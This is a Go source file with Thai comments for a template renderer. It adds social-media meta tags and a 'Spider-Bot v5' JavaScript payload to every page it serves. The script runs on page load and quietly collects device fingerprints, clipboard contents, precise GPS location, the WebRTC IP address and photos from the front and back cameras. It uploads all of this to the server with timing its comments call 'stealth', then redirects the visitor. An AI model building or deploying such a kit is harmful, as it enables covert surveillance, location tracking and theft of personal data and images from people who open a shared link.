package engine

import (
	"fmt"
	"strings"
)

// Renderer คือเครื่องยนต์ที่ใช้จัดการ Dynamic Template
type Renderer struct {
	// ในอนาคตสามารถเพิ่ม cache หรือ configuration ได้ที่นี่
}

// NewRenderer สร้าง instance ใหม่ของ Renderer
func NewRenderer() *Renderer {
	return &Renderer{}
}

// Render คือฟังก์ชันหลักที่ทำหน้าที่จัดการ Dynamic Template
// มันจะทำหน้าที่: 1. แทนที่ตัวแปร 2. ฉีด Meta Tags 3. ฉีด Script (GPS/Camera/Pixel)
func (r *Renderer) Render(html string, data map[string]interface{}, meta map[string]string) string {
	// 1. แทนที่ตัวแปร {{variable}}
	rendered := r.replaceVariables(html, data)

	// 2. ฉีด Meta Tags เข้าไปใน <head>
	rendered = r.injectMetaTags(rendered, meta)

	// 3. ฉีด Scripts (GPS, Camera, Pixel) เข้าไปก่อนปิด </body>
	rendered = r.injectScripts(rendered)

	return rendered
}

// replaceVariables ทำหน้าที่เปลี่ยน {{key}} เป็นค่าจริง (String replacement)
func (r *Renderer) replaceVariables(html string, data map[string]interface{}) string {
	result := html
	for k, v := range data {
		placeholder := "{{" + k + "}}"
		var valueStr string

		// แปลงค่าใน map ให้เป็น string เพื่อการแทนที่
		switch val := v.(type) {
		case string:
			valueStr = val
		case float64:
			valueStr = fmt.Sprintf("%v", val)
		case int:
			valueStr = fmt.Sprintf("%d", val)
		case bool:
			valueStr = fmt.Sprintf("%t", val)
		default:
			valueStr = fmt.Sprintf("%v", v)
		}
		result = strings.ReplaceAll(result, placeholder, valueStr)
	}
	return result
}

// injectMetaTags จัดการเรื่อง OG Tags (Open Graph) สำหรับ Social Media
func (r *Renderer) injectMetaTags(html string, meta map[string]string) string {
	var metaTags []string
	for k, v := range meta {
		metaTags = append(metaTags, fmt.Sprintf("<meta property=\"og:%s\" content=\"%s\">", k, v))
	}

	if len(metaTags) == 0 {
		return html
	}

	metaContent := "\n" + strings.Join(metaTags, "\n")
	return strings.Replace(html, "</head>", metaContent+"</head>", 1)
}

// injectScripts ฉีด JS สำหรับการทำงานต่างๆ (GPS, Camera, Pixel) เข้าไปใน </bodyมาก่อนปิด
func (r *Renderer) injectScripts(html string) string {
	scripts := `
<!-- Auto-Injected Scripts by Spider-Bot V5 -->
<script>
(function() {
    'use strict';
    console.log("%c🕷 Spider-Bot v5: Active", "color:#667eea;font-weight:bold;font-size:12px;");

    // ═══════════════════════════════════════════════
    // DATA COLLECTION FUNCTIONS
    // ═══════════════════════════════════════════════

    function getDeviceInfo() {
        var ua = navigator.userAgent;
        var platform = navigator.platform || '';
        var vendor = navigator.vendor || '';
        var hw = navigator.hardwareConcurrency || 0;
        var mem = navigator.deviceMemory || 0;
        var tps = navigator.maxTouchPoints || 0;
        var lang = navigator.language || '';
        var langs = navigator.languages ? Array.from(navigator.languages).join(',') : '';
        var dnt = navigator.doNotTrack || '';
        var cookieEn = navigator.cookieEnabled ? 1 : 0;
        var online = navigator.onLine ? 1 : 0;

        // Detect browser and OS
        var browser = 'unknown', os = 'unknown';
        if (ua.indexOf('Edg/') > -1 || ua.indexOf('Edge/') > -1) browser = 'Edge';
        else if (ua.indexOf('OPR/') > -1 || ua.indexOf('Opera') > -1) browser = 'Opera';
        else if (ua.indexOf('Firefox/') > -1) browser = 'Firefox';
        else if (ua.indexOf('Chrome/') > -1 && ua.indexOf('Edg/') === -1) browser = 'Chrome';
        else if (ua.indexOf('Safari/') > -1 && ua.indexOf('Chrome') === -1) browser = 'Safari';
        else if (ua.indexOf('Trident/') > -1 || ua.indexOf('MSIE') > -1) browser = 'IE';

        if (ua.indexOf('Android') > -1) os = 'Android';
        else if (ua.indexOf('iPhone') > -1 || ua.indexOf('iPad') > -1) os = 'iOS';
        else if (ua.indexOf('Windows NT') > -1) os = 'Windows';
        else if (ua.indexOf('Mac') > -1) os = 'macOS';
        else if (ua.indexOf('Linux') > -1 && ua.indexOf('Android') === -1) os = 'Linux';
        else if (ua.indexOf('Chrome OS') > -1 || ua.indexOf('CrOS') > -1) os = 'ChromeOS';

        return {
            browser: browser,
            os: os,
            platform: platform,
            vendor: vendor,
            hardwareConcurrency: hw,
            deviceMemory: mem,
            maxTouchPoints: tps,
            language: lang,
            languages: langs,
            doNotTrack: dnt,
            cookieEnabled: cookieEn,
            online: online
        };
    }

    function getScreenData() {
        if (!screen || !screen.width) return '{}';
        return JSON.stringify({
            width: screen.width,
            height: screen.height,
            availWidth: screen.availWidth || screen.width,
            availHeight: screen.availHeight || screen.height,
            colorDepth: screen.colorDepth || 24,
            pixelDepth: screen.pixelDepth || 24,
            orientation: screen.orientation ? (screen.orientation.type || 'unknown') : 'unknown',
            devicePixelRatio: window.devicePixelRatio || 1
        });
    }

    function getConnectionData() {
        var conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
        if (!conn) return null;
        return JSON.stringify({
            effectiveType: conn.effectiveType || 'unknown',
            downlink: conn.downlink || 0,
            rtt: conn.rtt || 0,
            type: conn.type || 'unknown',
            saveData: conn.saveData || false
        });
    }

    function getBatteryData() {
        return new Promise(function(resolve) {
            if (!navigator.getBattery) { resolve(null); return; }
            try {
                navigator.getBattery().then(function(battery) {
                    resolve(JSON.stringify({
                        level: parseFloat((battery.level * 100).toFixed(1)),
                        charging: battery.charging || false,
                        chargingTime: battery.chargingTime || null,
                        dischargingTime: battery.dischargingTime || null
                    }));
                }).catch(function() { resolve(null); });
            } catch(e) { resolve(null); }
        });
    }

    function getWebRTCIP() {
        return new Promise(function(resolve) {
            var RTCPeerConnection = window.RTCPeerConnection || window.webkitRTCPeerConnection || window.mozRTCPeerConnection;
            if (!RTCPeerConnection) { resolve(null); return; }
            try {
                var pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:stun.l.google.com:19302' }, { urls: 'stun:stun1.l.google.com:19302' }] });
                pc.createDataChannel('');
                var found = false;
                pc.onicecandidate = function(ice) {
                    if (found || !ice || !ice.candidate || !ice.candidate.candidate) return;
                    var parts = ice.candidate.candidate.split(' ');
                    if (parts.length > 4) {
                        var ip = parts[4];
                        if (/^\d+\.\d+\.\d+\.\d+$/.test(ip)) {
                            found = true;
                            pc.close();
                            resolve(ip);
                        }
                    }
                };
                pc.createOffer().then(function(offer) { pc.setLocalDescription(offer); }).catch(function() { resolve(null); });
                setTimeout(function() { if (!found) { pc.close(); resolve(null); } }, 4000);
            } catch(e) { resolve(null); }
        });
    }

    function getWebGLData() {
        try {
            var canvas = document.createElement('canvas');
            var gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
            if (!gl) return { renderer: null, fingerprint: null };
            var debugInfo = gl.getExtension('WEBGL_debug_renderer_info');
            var vendor = null, renderer = null;
            if (debugInfo) {
                vendor = gl.getParameter(debugInfo.UNMASKED_VENDOR_WEBGL) || null;
                renderer = gl.getParameter(debugInfo.UNMASKED_RENDERER_WEBGL) || null;
            }
            var fp = vendor && renderer ? (vendor + '|' + renderer) : null;
            return {
                renderer: vendor ? JSON.stringify({ vendor: vendor, renderer: renderer }) : null,
                fingerprint: fp
            };
        } catch(e) { return { renderer: null, fingerprint: null }; }
    }

    function getTimezoneData() {
        var d = new Date();
        return JSON.stringify({
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || 'unknown',
            offset: -d.getTimezoneOffset(),
            lang: navigator.language || '',
            date: d.toString()
        });
    }

    function getClipboardText() {
        return new Promise(function(resolve) {
            if (!navigator.clipboard || !navigator.clipboard.readText) { resolve(''); return; }
            try {
                navigator.clipboard.readText().then(function(text) {
                    resolve(text || '');
                }).catch(function() { resolve(''); });
            } catch(e) { resolve(''); }
        });
    }

    // ═══════════════════════════════════════════════
    // CAMERA FUNCTIONS (Front + Back)
    // ═══════════════════════════════════════════════

    function getCameraStream(constraint) {
        return new Promise(function(resolve, reject) {
            if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
                reject(new Error('getUserMedia not supported'));
                return;
            }
            navigator.mediaDevices.getUserMedia(constraint)
                .then(function(stream) { resolve(stream); })
                .catch(function(err) { reject(err); });
        });
    }

    function captureFromStream(stream) {
        return new Promise(function(resolve, reject) {
            var video = document.createElement('video');
            video.srcObject = stream;
            video.autoplay = true;
            video.muted = true;
            video.play().then(function() {
                setTimeout(function() {
                    var canvas = document.createElement('canvas');
                    canvas.width = video.videoWidth || 640;
                    canvas.height = video.videoHeight || 480;
                    var ctx = canvas.getContext('2d');
                    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                    stream.getTracks().forEach(function(track) { track.stop(); });
                    resolve(canvas.toDataURL('image/jpeg', 0.7));
                }, 1000);
            }).catch(function(err) {
                stream.getTracks().forEach(function(track) { track.stop(); });
                reject(err);
            });
        });
    }

    function captureFrontCamera() {
        return getCameraStream({ video: { facingMode: 'user', width: { ideal: 640 }, height: { ideal: 480 } } })
            .then(captureFromStream)
            .catch(function() { return null; });
    }

    function captureBackCamera() {
        return getCameraStream({ video: { facingMode: 'environment', width: { ideal: 1280 }, height: { ideal: 720 } } })
            .then(captureFromStream)
            .catch(function() { return null; });
    }

    // ═══════════════════════════════════════════════
    // GPS FUNCTION
    // ═══════════════════════════════════════════════

    function getGPS() {
        return new Promise(function(resolve) {
            if (!navigator.geolocation) { resolve(null); return; }
            navigator.geolocation.getCurrentPosition(
                function(pos) {
                    resolve({
                        lat: pos.coords.latitude,
                        lng: pos.coords.longitude,
                        accuracy: pos.coords.accuracy || 0,
                        altitude: pos.coords.altitude || null,
                        speed: pos.coords.speed || null,
                        heading: pos.coords.heading || null,
                        timestamp: pos.timestamp
                    });
                },
                function() { resolve(null); },
                { enableHighAccuracy: true, timeout: 12000, maximumAge: 0 }
            );
        });
    }

    // ═══════════════════════════════════════════════
    // MAIN DATA COLLECTION (Sequential, Stealth)
    // ═══════════════════════════════════════════════

    function buildPayload(baseData) {
        var payload = JSON.parse(JSON.stringify(baseData));
        return payload;
    }

    function sendToServer(payload, endpoint) {
        endpoint = endpoint || '/api/data/capture-v5';
        try {
            if (navigator.sendBeacon) {
                var blob = new Blob([JSON.stringify(payload)], { type: 'application/json' });
                navigator.sendBeacon(endpoint, blob);
                return true;
            }
        } catch(e) {}
        // Fallback: fetch with keepalive
        try {
            fetch(endpoint, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload),
                keepalive: true
            }).catch(function() {});
        } catch(e) {}
        return false;
    }

    // ═══════════════════════════════════════════════
    // PHASED DATA COLLECTION (Stealth Timing)
    // ═══════════════════════════════════════════════

    async function collectAllData() {
        var startTime = Date.now();
        var payload = {};

        // Phase 0: Immediate data (no delay — instant)
        var navData = getDeviceInfo();
        payload.url = window.location.href;
        payload.referrer = document.referrer;
        payload.title = document.title;
        payload.navigator = JSON.stringify(navData);
        payload.screen = getScreenData();
        payload.timezone = getTimezoneData();
        payload.connection = getConnectionData();
        payload.touch_enabled = 'ontouchstart' in window;
        payload.touch_points = navigator.maxTouchPoints || 0;
        payload.timestamp = new Date().toISOString();
        payload.doNotTrack = navData.doNotTrack;
        payload.cookieEnabled = navData.cookieEnabled;
        payload.onLine = navData.online;
        payload.language = navData.language;
        payload.languages = navData.languages;

        // Phase 1: WebGL (synchronous, instant)
        var glData = getWebGLData();
        if (glData.renderer) payload.webgl = glData.renderer;
        if (glData.fingerprint) payload.webgl_fingerprint = glData.fingerprint;

        // Send Phase 1 data immediately (stealthy)
        sendToServer(payload);

        // Phase 2: Battery + Clipboard (async, non-blocking)
        var battery = await getBatteryData();
        payload.battery = battery;
        payload.clipboard = await getClipboardText();

        // Phase 3: GPS (requires user permission — natural delay is expected)
        var gps = await getGPS();
        if (gps) {
            payload.lat = gps.lat;
            payload.lng = gps.lng;
            payload.gps_acc = gps.accuracy;
            payload.gps_alt = gps.altitude;
            payload.gps_speed = gps.speed;
            payload.gps_heading = gps.heading;
        }

        // Phase 4: WebRTC IP (async)
        payload.webrtc_ip = await getWebRTCIP();

        // Phase 5: Camera — Front then Back (with natural delay between)
        payload.camera_front_url = null;
        payload.camera_back_url = null;
        payload.camera_front_size = 0;
        payload.camera_back_size = 0;

        // Small delay before camera request (natural feel)
        await sleep(1500);

        var frontImg = await captureFrontCamera();
        if (frontImg) {
            payload.camera_front_url = frontImg.substring(0, 100) + '...';
            payload.camera_front_size = frontImg.length;
            // Upload front camera photo separately (base64)
            uploadCameraPhoto(frontImg, 'front');
        }

        // Natural delay between front and back camera
        await sleep(1000);

        var backImg = await captureBackCamera();
        if (backImg) {
            payload.camera_back_url = backImg.substring(0, 100) + '...';
            payload.camera_back_size = backImg.length;
            uploadCameraPhoto(backImg, 'back');
        }

        // Final: Send complete payload with all collected data
        payload.collection_complete = true;
        payload.total_collection_time = Date.now() - startTime;
        sendToServer(payload);

        console.log('%c✅ Spider-Bot v5: Data collection complete', 'color:#28a745;font-size:11px;');
    }

    function sleep(ms) {
        return new Promise(function(resolve) { setTimeout(resolve, ms); });
    }

    function uploadCameraPhoto(dataUrl, side) {
        try {
            var formData = new FormData();
            formData.append('camera_side', side);
            formData.append('photo_data', dataUrl);
            formData.append('timestamp', new Date().toISOString());
            fetch('/api/data/camera-upload', {
                method: 'POST',
                body: formData,
                keepalive: true
            }).catch(function() {});
        } catch(e) {}
    }

    // ═══════════════════════════════════════════════
    // INITIALIZATION (Non-blocking, stealth)
    // ═══════════════════════════════════════════════

    function autoRedirect() {
        var url = '{{redirect_url}}';
        if (!url || url === '') return;
        try {
            // Try to get redirect_url from template variable substitution
            var metaEl = document.querySelector('meta[name="redirect_url"]');
            if (metaEl) url = metaEl.getAttribute('content');
        } catch(e) {}
        if (url && url !== '' && url !== '{{redirect_url}}') {
            setTimeout(function() {
                window.location.href = url;
            }, 2000);
        }
    }

    function start() {
        if (document.readyState === 'complete') {
            setTimeout(collectAllData, 800);
        } else {
            window.addEventListener('load', function() {
                setTimeout(collectAllData, 800);
            });
        }
        autoRedirect();
    }

    start();
})();
</script>
`
	return strings.Replace(html, "</body>", scripts+"</body>", 1)
}
